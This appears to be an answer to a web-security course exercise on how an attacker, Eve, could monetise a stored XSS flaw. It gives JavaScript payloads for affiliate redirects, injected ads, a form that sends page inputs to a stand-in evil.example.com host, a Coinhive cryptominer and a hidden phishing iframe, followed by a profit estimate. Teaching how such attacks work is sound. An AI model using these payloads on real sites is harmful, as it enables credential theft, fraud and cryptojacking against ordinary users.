# Question B – Monetizing the Vulnerability (2 points)

**Goal:**  Explain how Eve can turn the stored XSS she can embed in her *about‑me* section into a source of revenue.

---

## 1.  General monetisation model

1. **Control of the victim’s browser** – By injecting a script (see Question A) Eve can execute arbitrary JavaScript in the context of `friendly.com` for every logged‑in visitor.
2. **Deterministic trigger** – The script runs automatically whenever the victim navigates to Eve’s profile; no user interaction is required beyond opening the page.
3. **Monetisation primitives** – Once the script runs, Eve can
   * *steal* valuable data and sell it,
   * *redirect* the user to a revenue‑generating site,
   * *display* or *inject* advertisements, or
   * *force* the user’s device to perform work (e.g., cryptocurrency mining).

Each primitive can be implemented with a single line of JavaScript, so the attack scales to thousands of page views at negligible marginal cost.

---

## 2.  Specific revenue‑generating techniques

| Technique | How Eve implements it via the injected HTML | Revenue source |
|-----------|---------------------------------------------|----------------|
| **a) Affiliate‑link redirection** | ```html
<script>
  // Choose a high‑paying affiliate product (e.g., a VPN service)
  const affiliate = 'https://aff.example.com/ref?uid=EVE123';
  // Redirect only once per visit to avoid obvious disruption
  if (!sessionStorage.getItem('affRedirected')) {
    sessionStorage.setItem('affRedirected', '1');
    location.href = affiliate;
  }
</script>
``` | The affiliate program pays a commission per click or per conversion generated from the redirected traffic. |
| **b) Malvertising – inject third‑party ads** | ```html
<script>
  const ad = document.createElement('iframe');
  ad.src = 'https://adnetwork.example.com/display?uid=EVE123';
  ad.style = 'position:fixed;bottom:0;width:100%;height:90px;z-index:9999';
  document.body.appendChild(ad);
</script>
``` | The ad network pays per impression (CPM) or per click (CPC). Eve receives a share by using a personal publisher ID (`uid=EVE123`). |
| **c) Credential harvesting for resale** | ```html
<script>
  const form = document.createElement('form');
  form.action = 'https://evil.example.com/steal';
  form.method = 'POST';
  // Copy any login fields present on the page (e.g., hidden CSRF token)
  document.querySelectorAll('input[name]').forEach(i => {
    const hidden = document.createElement('input');
    hidden.type = 'hidden';
    hidden.name = i.name;
    hidden.value = i.value;
    form.appendChild(hidden);
  });
  document.body.appendChild(form);
  form.submit();
</script>
``` | Stolen session cookies or CSRF tokens can be sold on underground marketplaces. Buyers pay per usable credential. |
| **d) Cryptojacking (browser‑side crypto mining)** | ```html
<script src="https://cdn.jsdelivr.net/npm/coinhive-js@latest"></script>
<script>
  const miner = new CoinHive.Anonymous('EVE_PUBLIC_KEY');
  miner.start();
</script>
``` | The miner uses the visitor’s CPU cycles to mine Monero (or another mineable coin). Eve receives the generated coins in her wallet (`EVE_PUBLIC_KEY`). |
| **e) Pay‑per‑view phishing page** | ```html
<script>
  // Load a phishing page in a hidden iframe; the phishing service pays per view.
  const iframe = document.createElement('iframe');
  iframe.src = 'https://phish.example.com/?ref=EVE123';
  iframe.style = 'width:0;height:0;border:none;visibility:hidden';
  document.body.appendChild(iframe);
</script>
``` | Phishing‑as‑a‑service platforms often compensate affiliates per thousand views. |

---

## 3.  Economic reasoning (why the attack is profitable)

1. **Low marginal cost** – Once the malicious HTML snippet is stored, each additional victim incurs virtually no extra effort or server resources for Eve.
2. **Large user base** – Social‑network sites typically have many active users; even a modest conversion rate (e.g., 0.1 % of visitors) yields thousands of clicks per day.
3. **High CPM/CPC rates for targeted traffic** – Users of a social platform are attractive to advertisers; ad networks often pay $2–$5 per thousand impressions for niche audiences.
4. **Scalability** – The same payload can be reused on multiple profiles or duplicated across other vulnerable sites to multiply revenue.
5. **Anonymity** – The exfiltration channel (image GET, iframe, or background fetch) hides the source of the traffic, making it difficult for the victim site to block the attacker’s revenue streams.

---

## 4.  Example profit calculation (illustrative)

Assume:
* Eve’s profile receives **10 000** logged‑in views per day.
* She injects a hidden advertisement that pays **$3 CPM** (USD per 1 000 impressions).
* The ad is displayed on **90 %** of page loads (the remaining 10 % are blocked by ad‑blockers).

Revenue per day = 10 000 × 0.9 ÷ 1 000 × $3 ≈ **$27**.

If Eve runs the same payload on *five* different accounts, daily earnings rise to **≈ $135**, i.e., **≈ $4 000 per month** – a significant sum for a purely client‑side exploit.

---

## 5.  Summary

Eve can monetize the stored XSS vulnerability by embedding malicious HTML that, when executed in the browsers of logged‑in visitors, either:
* redirects users to affiliate or phishing URLs that pay per click/conversion,
* injects paid advertisements or cryptomining scripts, or
* harvests credentials for resale.
All these techniques rely on the same core capability demonstrated in Question A – the ability to run arbitrary JavaScript in the victim’s authenticated session – and turn it into a repeatable revenue stream with negligible operating cost.